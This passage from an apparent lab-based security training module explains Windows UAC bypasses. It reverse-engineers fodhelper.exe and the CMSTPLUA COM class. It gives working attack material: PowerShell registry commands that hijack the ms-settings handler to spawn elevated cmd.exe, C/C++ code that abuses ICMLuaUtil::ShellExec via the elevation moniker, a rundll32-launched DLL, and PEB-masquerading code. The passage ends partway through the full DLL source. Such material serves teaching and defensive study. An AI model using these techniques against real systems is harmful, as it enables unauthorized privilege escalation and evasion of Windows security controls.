* **fodhelper.exe.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\fodhelper.exe.i64`

---

Based on the AppInfo and `consent.exe` analysis, executables are eligible for auto-elevation if their manifest sets `autoElevate` to `true` or if they appear in the `AutoApproveEXEList`. Such executables are `valuable targets for attackers` attempting to bypass UAC and gain elevated privileges.

`Fodhelper.exe` is an auto-elevated Windows binary for managing [Features on Demand (FoD)](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/features-on-demand-v2--capabilities?view=windows-11) and is [frequently abused for UAC bypass](https://attack.mitre.org/groups/G1006/#:~:text=Enterprise,privileges.%5B1%5D). Running `fodhelper.exe` normally opens the Windows Settings Optional Features page.

![GIF showcasing the execution of 'fodhelper' in Command Prompt.](images/module-334-014.gif)<br>

To view the `fodhelper.exe` manifest, we can use the `sigcheck` tool from Sysinternals. `Sigcheck` is a command-line utility that displays file version number, timestamp information, and digital signature details, including certificate chains. By dumping `fodhelper`'s manifest using `sigcheck.exe`, we can see that `autoElevate` is set to `true`.

```powershell
PS C:\Users\Administrator\Desktop\SysinternalsSuite> .\sigcheck.exe -m C:\Windows\System32\fodhelper.exe

Sigcheck v2.90 - File version and signature viewer
Copyright (C) 2004-2022 Mark Russinovich
Sysinternals - www.sysinternals.com

c:\windows\system32\fodhelper.exe:
        Verified:       Signed
        Signing date:   11:21 PM 5/7/2021
        Publisher:      Microsoft Windows
        Company:        Microsoft Corporation
        Description:    Features On Demand Helper
        Product:        Microsoft« Windows« Operating System
        Prod version:   10.0.20348.1
        File version:   10.0.20348.1 (WinBuild.160101.0800)
        MachineType:    64-bit
        Manifest:
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!-- Copyright (c) Microsoft Corporation -->
<assembly
   xmlns="urn:schemas-microsoft-com:asm.v1"
   xmlns:asmv3="urn:schemas-microsoft-com:asm.v3"
   manifestVersion="1.0">
 <assemblyIdentity type="win32" publicKeyToken="6595b64144ccf1df" name="Microsoft.Windows.FodHelper" version="5.1.0.0" processorArchitecture="amd64"/>
 <description>Features On Demand Helper UI</description>
 <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
  <security>
      <requestedPrivileges>
          <requestedExecutionLevel
            level="requireAdministrator"
          />
      </requestedPrivileges>
  </security>
 </trustInfo>
 <asmv3:application>
    <asmv3:windowsSettings xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">
        <dpiAware>true</dpiAware>
        <autoElevate>true</autoElevate>    <------
    </asmv3:windowsSettings>
 </asmv3:application>
</a
ssembly>
```
In the previous section, we examined part of the `WinMain` function, which is the entry point of `consent.exe`. At line 14, `WinMain` calls the static member function `WinMainWorker` of the specialized class template `CComMainExeModuleT<FodHelperComObjMainExeModule, CComGlobalStateT<CMTAApartmentTraitsT<CEmptyType>>>`, passing the first command-line argument `pNumArgs[0]` and the full argument array `v5`, and stores its return value in `v7`:

```c
int __stdcall WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nShowCmd)
{
  const WCHAR *CommandLineW; // rax
  LPWSTR *v5; // rax
  signed int LastError; // ecx
  unsigned int v7; // eax
  int pNumArgs[6]; // [rsp+20h] [rbp-18h] BYREF

  HeapSetInformation(0i64, HeapEnableTerminationOnCorruption, 0i64, 0i64);
  CommandLineW = GetCommandLineW();
  v5 = CommandLineToArgvW(CommandLineW, pNumArgs);
  if ( v5 )
  {
    v7 = CComMainExeModuleT<FodHelperComObjMainExeModule,CComGlobalStateT<CMTAApartmentTraitsT<CEmptyType>>>::WinMainWorker(
           (unsigned int)pNumArgs[0],
           v5);
  }

// <SNIP>
```

At line 111 of `CComMainExeModuleT<...>::WinMainWorker`, the function initializes a [SHELLEXECUTEINFOW](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/ns-shellapi-shellexecuteinfow) structure and calls `ShellExecuteExW` with the verb [open](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/ns-shellapi-shellexecuteinfoa#:~:text=open%3A%20Opens%20the%20file%20specified%20by%20the%20lpFile%20parameter.%20The%20file%20can%20be%20an%20executable%20file%2C%20a%20document%20file%2C%20or%20a%20folder.) on the URI `ms-settings:optionalfeatures`, which opens the Windows Settings app to the `Optional Features` page instead of running a traditional executable.


```c
__int64 __fastcall CComMainExeModuleT<FodHelperComObjMainExeModule,CComGlobalStateT<CMTAApartmentTraitsT<CEmptyType>>>::WinMainWorker(
        int a1,
        __int64 a2)
{
// <SNIP>

    if ( !v10 )
    {
      memset_0(&pExecInfo, 0, sizeof(pExecInfo));
      pExecInfo.hwnd = 0i64;
      pExecInfo.lpVerb = L"open";
      pExecInfo.cbSize = 112;
      pExecInfo.lpFile = L"ms-settings:optionalfeatures";
      pExecInfo.fMask = 1280;
      pExecInfo.nShow = 1;
      ShellExecuteExW(&pExecInfo);
      CChkMacroETWLoggerT<CEmptyType>::LogHResultEvent(0i64);
      CChkMacroETWLoggerT<CEmptyType>::LogHResultEvent(0i64);
      goto LABEL_79;
    }

// <SNIP>
```

Windows stores verb handlers under `HKEY_CLASSES_ROOT\CLSID\{object_clsid}\Shell\verb`. The `verb\command` subkey’s `(Default)` value determines what runs when the verb is invoked. `ShellExecuteEx` can delegate execution to a COM-backed handler using `DelegateExecute`, which overrides the default command. For the `ms-settings` `open` action, `ShellExecuteEx` delegates to Association Launch Execute Command (`{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}`) in `C:\Windows\System32\windows.storage.dll`.

![Registry Editor at HKEY_CLASSES_ROOT\ms-settings\Shell\Open\Command, highlighting DelegateExecute (REG_SZ) set to {4ed3a719-cea8-4bd9-910d-e252f997afc2}.](images/module-334-015.png)

```shell
C:\Users\Administrator>reg query "HKCR\CLSID\{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}"

HKEY_CLASSES_ROOT\CLSID\{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}
    (Default)    REG_SZ    Association Launch Execute Command

HKEY_CLASSES_ROOT\CLSID\{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}\InProcServer32
HKEY_CLASSES_ROOT\CLSID\{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}\SupportedProtocols


C:\Users\Administrator>reg query "HKEY_CLASSES_ROOT\CLSID\{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}\InProcServer32"

HKEY_CLASSES_ROOT\CLSID\{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}\InProcServer32
    (Default)    REG_SZ    C:\Windows\System32\windows.storage.dll   <---
    ThreadingModel    REG_SZ    Both
```


`HKEY_CLASSES_ROOT` merges `HKEY_LOCAL_MACHINE\Software\Classes` and `HKEY_CURRENT_USER\Software\Classes`, with user-specific entries taking priority. Because `HKCU` entries do not require elevated privileges, the `ms-settings` protocol handler can be hijacked by creating a user-scoped key that overrides the machine's `DelegateExecute`, allowing arbitrary commands to run elevated.

To hijack the `ms-settings` `open` command, create the following `HKCU` keys and values so that `(Default)` points to the target program and `DelegateExecute` is cleared:

```powershell
PS C:\Users\kevin> New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force

PS C:\Users\kevin> Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value "C:\Windows\system32\notepad.exe" -Force

PS C:\Users\kevin> New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
```

![Registry Editor at HKEY_CURRENT_USER\Software\Classes\ms-settings\Shell\Open\command showing (Default) set to C:\Windows\System32\notepad.exe and a DelegateExecute string value present.](images/module-334-016.png)

After this modification, running `fodhelper.exe` triggers `ShellExecuteExW` with `open ms-settings:optionalfeatures`, which executes the overridden `HKCU` command and launches `notepad.exe` at High Integrity:

![Process Hacker (Administrator) shows fodhelper.exe launched from C:\Windows\System32; process list highlights powershell.exe (Medium integrity) and several High integrity processes including ProcessHacker.exe, regedit.exe, and notepad.exe.](images/module-334-017.png)<br>

The same thing can be done to run a `cmd.exe` process with elevated privileges. Simply change the value from `(Default)` value to `cmd.exe`.

```powershell
PS C:\Users\kevin> Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value "C:\Windows\system32\cmd.exe" -Force
```

A `cmd.exe` process with high integrity will be created as soon as `fodhelper.exe` is run.

```shell
C:\Windows\system32>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== ========
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Disabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Disabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Disabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Disabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Disabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
SeRestorePrivilege                        Restore files and directories                                      Disabled
SeShutdownPrivilege                       Shut down the system                                               Disabled
SeDebugPrivilege                          Debug programs                                                     Disabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Disabled
SeUndockPrivilege                         Remove computer from docking station                               Disabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Disabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Disabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Disabled
SeTimeZonePrivilege                       Change the time zone                                               Disabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Disabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Disabled

```

Changes can be reverted by simply removing the custom keys as follows:

```powershell
PS C:\Users\kevin> Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Recurse -Force
```


# ICMLuaUtil UAC bypass Analysis - T1564.010
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **OleViewDotNet.exe**: `C:\Users\Administrator\Desktop\OleViewDotNet\OleViewDotNet.exe`
- **cmlua.dll.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\cmlua.dll.i64`
- **COMDll.dll**: `C:\Users\kevin\Desktop\COMDll.dll`
- **PebComAbuse.exe**: `C:\Users\kevin\Desktop\PebComAbuse.exe`
- **rpcss.dll.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\rpcss.dll.i64`
- **ICMLuaBypass01.run**: `C:\Users\kevin\Desktop\ICMLuaBypassTrace\ICMLuaBypass01.run`

---

So far, we have only briefly examined elevated COM classes. The [COM elevation moniker](https://learn.microsoft.com/en-us/windows/win32/com/the-com-elevation-moniker) allows applications running under User Account Control to activate COM classes with elevated privileges. One such class is `CMSTPLUA`, which is used by Windows Connection Manager.

The `CMSTPLUA` COM configuration is stored under `HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\{3E5FC7F9-9A51-4367-9063-A120244FBEC7}`.

![Registry Editor showing HKLM\SOFTWARE\Classes\CLSID\{3E5FC7F9-9A51-4367-9063-A120244FBEC7} with values including AppId {3E5FC7F9-9A51-4367-9063-A120244FBEC7} and LocalizedString %SystemRoot%\System32\cmstplua.dll,-100.](images/module-334-024.png)<br>

The `Elevation` subkey contains the `Enabled` value set to `0x1`, which indicates that the COM class will attempt to elevate its privileges.

![Registry Editor at HKLM\SOFTWARE\Classes\CLSID\{3E5FC7F9-9A51-4367-9063-A120244FBEC7}\Elevation showing Description “Connection Manager” and Enabled (REG_DWORD) set to 1.](images/module-334-023.png)<br>

From the analysis of the Application Information Service and `consent.exe` we previously conducted, a COM class qualifies for auto-elevation if its CLSID is listed in `COMAutoApprovalList` under `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\UAC`. This list includes the `CMSTPLUA` CLSID `{3E5FC7F9-9A51-4367-9063-A120244FBEC7}`.

![Registry Editor at HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\UAC\COMAutoApprovalList, showing a list of GUID values (REG_DWORD) set to 1, with {3E5FC7F9-9A51-4367-9063-A120244FBEC7} highlighted.](images/module-334-022.png)<br>

To view the interfaces implemented by the `CMSTPLUA` COM class, we can use [OleView](https://github.com/tyranid/oleviewdotnet). `OleView` can enumerate COM objects, list interfaces, create instances, and invoke methods. Run OleView with administrative rights, then select `Registry -> CLSIDs` to list the available classes.

![OleView .NET v1.11 (Administrator, 64‑bit) with the Registry menu open, showing options: CLSIDs, CLSIDs By Name, CLSIDs By Server, and CLSIDs By Local Server.](images/module-334-021.png)<br>

Filter by the GUID `3E5FC7F9-9A51-4367-9063-A120244FBEC7`, set the mode to _"Contains"_, and apply the filter.

![OleView .NET v1.11 (Administrator, 64‑bit) on the CLSIDs tab, with the filter set to {3E5FC7F9-9A51-4367-9063-A120244FBEC7} (mode: Contains) and a CLSID results list below.](images/module-334-020.png)<br>

Multiple interfaces appear in the results, namely `ICMLuaUtil`, `ICmstpLua`, `ICmstpLua2`, and `IUnknown` (base COM interface):

![OleView .NET v1.11 (Administrator, 64‑bit) filtering CLSIDs for {3E5FC7F9-9A51-4367-9063-A120244FBEC7} (CMSTPLUA), showing interfaces ICMLuaUtil, ICmstplua, and ICmstplua2.](images/module-334-019.png)<br>

Hovering an interface displays its `Name`, `IID`, `ProxyCLSID`, and `VTable` address.

![OleView .NET v1.11 (Administrator, 64‑bit) filtered to CLSID {3E5FC7F9-9A51-4367-9063-A120244FBEC7} (CMSTPLUA); interface ICMLuaUtil is selected, showing a tooltip with its IID/ProxyCLSID and vtable address in cmlua.dll.](images/module-334-018.png)<br>

Let's load `cmlua.dll` into IDA to analyze the `ICMLuaUtil` interface and its methods. Navigate to its VTable at offset `cmlua.dll+0x7360` (`0x180007360`). This table contains many methods, including `?ShellExec@CCMLuaUtil@@UEAAJPEBG00KK@Z`.

```text
<SNIP>

.rdata:0000000180007360 ; const CCMLuaUtil::`vftable'
.rdata:0000000180007360 ??_7CCMLuaUtil@@6B@ dq offset ?QueryInterface@CCMLuaUtil@@UEAAJAEBU_GUID@@PEAPEAX@Z
.rdata:0000000180007360                                         ; DATA XREF: CCMLuaUtil::`scalar deleting destructor'(uint)+12↑o
.rdata:0000000180007360                                         ; CClassFactory::CreateInstance(IUnknown *,_GUID const &,void * *)+41↑o
.rdata:0000000180007360                                         ; CCMLuaUtil::QueryInterface(_GUID const &,void * *)
.rdata:0000000180007368                 dq offset ?AddRef@CClassFactory@@UEAAKXZ ; CClassFactory::AddRef(void)
.rdata:0000000180007370                 dq offset ?Release@CCMLuaUtil@@UEAAKXZ ; CCMLuaUtil::Release(void)
.rdata:0000000180007378                 dq offset ?SetRasCredentials@CCMLuaUtil@@UEAAJPEBG00H@Z ; CCMLuaUtil::SetRasCredentials(ushort const *,ushort const *,ushort const *,int)
.rdata:0000000180007380                 dq offset ?SetRasEntryProperties@CCMLuaUtil@@UEAAJPEBG0PEAPEAGK@Z ; CCMLuaUtil::SetRasEntryProperties(ushort const *,ushort const *,ushort * *,ulong)
.rdata:0000000180007388                 dq offset ?DeleteRasEntry@CCMLuaUtil@@UEAAJPEBG0@Z ; CCMLuaUtil::DeleteRasEntry(ushort const *,ushort const *)
.rdata:0000000180007390                 dq offset ?LaunchInfSection@CCMLuaUtil@@UEAAJPEBG00H@Z ; CCMLuaUtil::LaunchInfSection(ushort const *,ushort const *,ushort const *,int)
.rdata:0000000180007398                 dq offset ?LaunchInfSectionEx@CCMLuaUtil@@UEAAJPEBG0K@Z ; CCMLuaUtil::LaunchInfSectionEx(ushort const *,ushort const *,ulong)
.rdata:00000001800073A0                 dq offset ?CreateLayerDirectory@CCMLuaUtil@@UEAAJPEBG@Z ; CCMLuaUtil::CreateLayerDirectory(ushort const *)
.rdata:00000001800073A8                 dq offset ?ShellExec@CCMLuaUtil@@UEAAJPEBG00KK@Z ; CCMLuaUtil::ShellExec(ushort const *,ushort const *,ushort const *,ulong,ulong)  <---------
.rdata:00000001800073B0                 dq offset ?SetRegistryStringValue@CCMLuaUtil@@UEAAJHPEBG00@Z ; CCMLuaUtil::SetRegistryStringValue(int,ushort const *,ushort const *,ushort const *)
.rdata:00000001800073B8                 dq offset ?DeleteRegistryStringValue@CCMLuaUtil@@UEAAJHPEBG0@Z ; CCMLuaUtil::DeleteRegistryStringValue(int,ushort const *,ushort const *)

<SNIP>
```

The `CCMLuaUtil::ShellExec` method enables arbitrary process execution through `ShellExecuteExW`.

```c
__int64 __fastcall CCMLuaUtil::ShellExec(
        CCMLuaUtil *this,
        const unsigned __int16 *a2,
        const unsigned __int16 *a3,
        const unsigned __int16 *a4,
        unsigned int a5,
        int a6)
{
  unsigned int v9; // ebx
  signed int LastError; // eax
  signed int v11; // ecx
  SHELLEXECUTEINFOW pExecInfo; // [rsp+20h] [rbp-78h] BYREF

  memset_0(&pExecInfo, 0, sizeof(pExecInfo));
  pExecInfo.fMask = a5;
  pExecInfo.nShow = a6;
  pExecInfo.cbSize = 112;
  pExecInfo.lpFile = a2;
  pExecInfo.lpParameters = a3;
  pExecInfo.lpDirectory = a4;
  v9 = 0;
  if ( ShellExecuteExW(&pExecInfo) )
  {
    if ( pExecInfo.hProcess )
    {
      WaitForSingleObject(pExecInfo.hProcess, 0xEA60u);
      CloseHandle(pExecInfo.hProcess);
    }
  }
  else
  {
    LastError = GetLastError();

// <SNIP>
```

[The following C++ code](https://gist.github.com/Volfar/26aefa4614fff1601b24fe01eb086ee3) shows how `ICMLuaUtil` can be abused for UAC bypass. The COM library is initialized through `CoInitialize`. GUIDs for `CMSTPLUA` and `ICMLuaUtil` are converted to structures. `CoCreateInstanceAsAdmin` is then invoked. If successful, an instance of `ICMLuaUtil` running with elevated privileges is obtained. The `ShellExec` method of `ICMLuaUtil` is then called to launch `cmd.exe` with administrative rights. Throughout the process, `HRESULT` return values are checked, and `CoUninitialize` is called at the end to clean up the COM library.

```c
int main(int argc, char **argv)
{
    HRESULT hr;
    ICMLuaUtil * CMLuaUtil = NULL;
    CLSID clsidICMLuaUtil = { 0 };
    IID iidICMLuaUtil = { 0 };

    hr = CoInitialize(NULL);

    if (FAILED(hr))
    {
        cout << "Failed to initialize security. " 
            << "Error code = 0x" 
            << hex << hr << endl;
        CoUninitialize();
        return 1;
    }

    CLSIDFromString(CLSID_CMSTPLUA, &clsidICMLuaUtil);
    IIDFromString(IID_ICMLuaUtil, &iidICMLuaUtil);

    hr = CoCreateInstanceAsAdmin(NULL, clsidICMLuaUtil, iidICMLuaUtil, (PVOID*)&CMLuaUtil);
    if (FAILED(hr))
    {
        cout << "Failed to create instance as admin " 
            << "Error code = 0x" 
            << hex << hr << endl;
        CoUninitialize();
        return 1;
    }
    
    
    hr = CMLuaUtil->lpVtbl->ShellExec(CMLuaUtil, (LPCTSTR)L"C:\\Windows\\system32\\cmd.exe", NULL, NULL, SEE_MASK_DEFAULT, SW_SHOW);
    if (FAILED(hr))
    {
        cout << "Failed to shell exec " 
            << "Error code = 0x" 
            << hex << hr << endl;
        CoUninitialize();
        return 1;
    }

    CoUninitialize();
    return 0;
}
```

[CoCreateInstanceAsAdmin](https://gist.github.com/Volfar/26aefa4614fff1601b24fe01eb086ee3#file-icmluautiluacbypass-cpp-L107) uses the elevation moniker to instantiate the COM class with elevated privileges:

```c
HRESULT CoCreateInstanceAsAdmin(HWND hwnd, REFCLSID rclsid, REFIID riid, __out void ** ppv)
{
    BIND_OPTS3 bo;
    WCHAR  wszCLSID[MAX_PATH] = {0};
    WCHAR  wszMonikerName[MAX_PATH] = {0};

    StringFromGUID2(rclsid, wszCLSID, sizeof(wszCLSID)/sizeof(wszCLSID[0])); 
    HRESULT hr = StringCchPrintfW(wszMonikerName, sizeof(wszMonikerName)/sizeof(wszMonikerName[0]), L"Elevation:Administrator!new:%s", wszCLSID);
    if (FAILED(hr))
        return hr;
    memset(&bo, 0, sizeof(bo));
    bo.cbStruct = sizeof(bo);
    bo.hwnd = hwnd;
    bo.dwClassContext  = CLSCTX_LOCAL_SERVER;
    return CoGetObject(wszMonikerName, &bo, riid, ppv);
}
```

Finally, [ICMLuaUtil::ShellExec](https://gist.github.com/Volfar/26aefa4614fff1601b24fe01eb086ee3#file-icmluautiluacbypass-cpp-L156) is used to launch `cmd.exe`.

```c
    hr = CMLuaUtil->lpVtbl->ShellExec(CMLuaUtil, (LPCTSTR)L"C:\\Windows\\system32\\cmd.exe", NULL, NULL, SEE_MASK_DEFAULT, SW_SHOW);
    if (FAILED(hr))
    {
        cout << "Failed to shell exec " 
            << "Error code = 0x" 
            << hex << hr << endl;
        CoUninitialize();
        return 1;
    }
```

Once compiled, running this code triggers a UAC prompt:

![User Account Control prompt asking to allow ICMLuaUtilUACbypass.exe from an unknown publisher (file origin: hard drive) to make changes to the device, with Yes and No buttons.](images/module-334-025.png)<br>

This happens because the executable does not satisfy trusted directory and signature validation. To activate an elevated COM class, the executable must reside in a `trusted directory` and pass Microsoft signature checks. This can be bypassed with a LOLBIN such as [rundll32.exe](https://lolbas-project.github.io/lolbas/Binaries/Rundll32/). We can then craft a simple DLL that exports the same function as `COMRun`. The full source code of the DLL, which we will name `COMDll.dll`, is provided at the end of this section.

```c
extern "C" __declspec(dllexport) int WINAPI COMRun(void)
{
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE)
        return 1;

    ICMLuaUtil* pElevated = nullptr;

    hr = CoCreateInstanceAsAdmin(NULL, CLSID_CMSTPLUA, IID_ICMLuaUtil, (void**)&pElevated);
    if (FAILED(hr) || !pElevated) {
        CoUninitialize();
        return 1;
    }

    hr = pElevated->lpVtbl->ShellExec(
        pElevated,
        L"C:\\Windows\\System32\\cmd.exe",
        nullptr,
        nullptr,
        0,
        SW_SHOW
    );

    pElevated->lpVtbl->Release(pElevated);
    CoUninitialize();

    return SUCCEEDED(hr) ? 0 : 1;
}
```

Executing it with `rundll32.exe` results in an elevated `cmd.exe` without any UAC prompt:

```shell
C:\Users\kevin>rundll32.exe C:\Users\kevin\Desktop\COMDll.dll,COMRun
```

The spawned elevated `cmd.exe` holds a set of all privileges:

```shell
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== ========
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Disabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Disabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Disabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Disabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Disabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
SeRestorePrivilege                        Restore files and directories                                      Disabled
SeShutdownPrivilege                       Shut down the system                                               Disabled
SeDebugPrivilege                          Debug programs                                                     Disabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled
<SNIP>
```

Alternatively, the Application Information Service check can be bypassed by using [PEB Masquerading/Process Argument Spoofing (T1564.010)](https://www.ired.team/offensive-security/defense-evasion/masquerading-processes-in-userland-through-_peb). When a process requests a COM class instance, it sends an RPC request to SCM through `SCMActivatorCreateInstance` in `rpcss.dll`. This call triggers `CoAicGetTokenForCOM` in `ole32.dll`, which performs the same integrity checks enforced by the Application Information Service and applies them in the same way as `ShellExecuteExW` through `AicLaunchAdminProcess`.

`CoAicGetTokenForCOM` receives a parameter of type `lpRequestorPath`, which is the full path of the requesting executable. SCM retrieves this path from the RPCSS `ProcessSignature` structure, which corresponds to the main executable path stored in the `LDR_DATA_TABLE_ENTRY` inside the process PEB.

If the process modifies its `FullDllName` field in `LDR_DATA_TABLE_ENTRY` to reference a benign executable such as `explorer.exe` or `notepad.exe`, the AppInfo checks can be bypassed and the elevated COM class can be created without triggering a UAC prompt.

One possible way to achieve this could look like the following:

```c
PEB* peb = (PEB*) NtGetPeb();

RtlEnterCriticalSection(peb->FastPebLock);

PLDR_DATA_TABLE_ENTRY pStartModuleInfo = (PLDR_DATA_TABLE_ENTRY) peb->Ldr->InLoadOrderModuleList.Flink;
PLDR_DATA_TABLE_ENTRY pNextModuleInfo  = (PLDR_DATA_TABLE_ENTRY) peb->Ldr->InLoadOrderModuleList.Flink;

WCHAR wExeFileName[MAX_PATH];
GetModuleFileNameW(NULL, wExeFileName, MAX_PATH);

do {
    if (_wcsicmp(wExeFileName, pNextModuleInfo->FullDllName.Buffer) == 0) {
        RtlInitUnicodeString(&pNextModuleInfo->FullDllName, L"C:\\Windows\\system32\\notepad.exe");
        break;
    }

    pNextModuleInfo = (PLDR_DATA_TABLE_ENTRY) pNextModuleInfo->InLoadOrderLinks.Flink;
} while (pNextModuleInfo != pStartModuleInfo);
```

The `PebComAbuse.exe` artifact illustrates the use of the PEB Masquerading technique. The binary modifies the `LDR_DATA_TABLE_ENTRY` structure to reference the executable `C:\Windows\explorer.exe`. The full source code of `PebComAbuse.cpp` is provided at the end of this section. 


```shell
C:\Users\kevin\Desktop>PebComAbuse.exe
[+] ICMLuaUtil PEB Masquerading PoC
[+] PEB masquerading done (pretending to be explorer.exe)
[+] Got elevated ICMLuaUtil instance
[+] ShellExec success, elevated cmd.exe should be running
```


```shell
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== ========
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Disabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Disabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Disabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Disabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Disabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
<SNIP>
```

---
### Sources

<details>
<summary>Click here to display the complete C++ source of <code>COMDll.dll</code></summary>


```cpp
#include "pch.h"

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <Windows.h>
#include <objbase.h>
#include <strsafe.h>
#include <shellapi.h>

#pragma comment(lib, "ole32.lib")

struct ICMLuaUtil;

struct ICMLuaUtilVtbl {
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil* This, REFIID riid, void** ppvObject);
    ULONG(STDMETHODCALLTYPE* AddRef)(ICMLuaUtil* This);
    ULONG(STDMETHODCALLTYPE* Release)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* Method1)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* Method2)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* Method3)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* Method4)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* Method5)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* Method6)(ICMLuaUtil* This);
    HRESULT(STDMETHODCALLTYPE* ShellExec)(ICMLuaUtil* This,
        LPCWSTR lpFile,
        LPCWSTR lpParameters,
        LPCWSTR lpDirectory,
        ULONG   fMask,
        ULONG   nShow);
};

struct ICMLuaUtil {
    const ICMLuaUtilVtbl* lpVtbl;
};

const CLSID CLSID_CMSTPLUA = { 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
const IID   IID_ICMLuaUtil = { 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

HRESULT CoCreateInstanceAsAdmin(HWND hwnd, REFCLSID rclsid, REFIID riid, void** ppv)
{
    WCHAR szCLSID[64] = { 0 };
    WCHAR szMoniker[256] = { 0 };

    if (StringFromGUID2(rclsid, szCLSID, ARRAYSIZE(szCLSID)) == 0)
        return E_FAIL;

    HRESULT hr = StringCchPrintfW(szMoniker, ARRAYSIZE(szMoniker),
        L"Elevation:Administrator!new:%s", szCLSID);
    if (FAILED(hr))
        return hr;

    BIND_OPTS3 bo;
    ZeroMemory(&bo, sizeof(bo));
    bo.cbStruct = sizeof(BIND_OPTS3);
    bo.hwnd = hwnd;
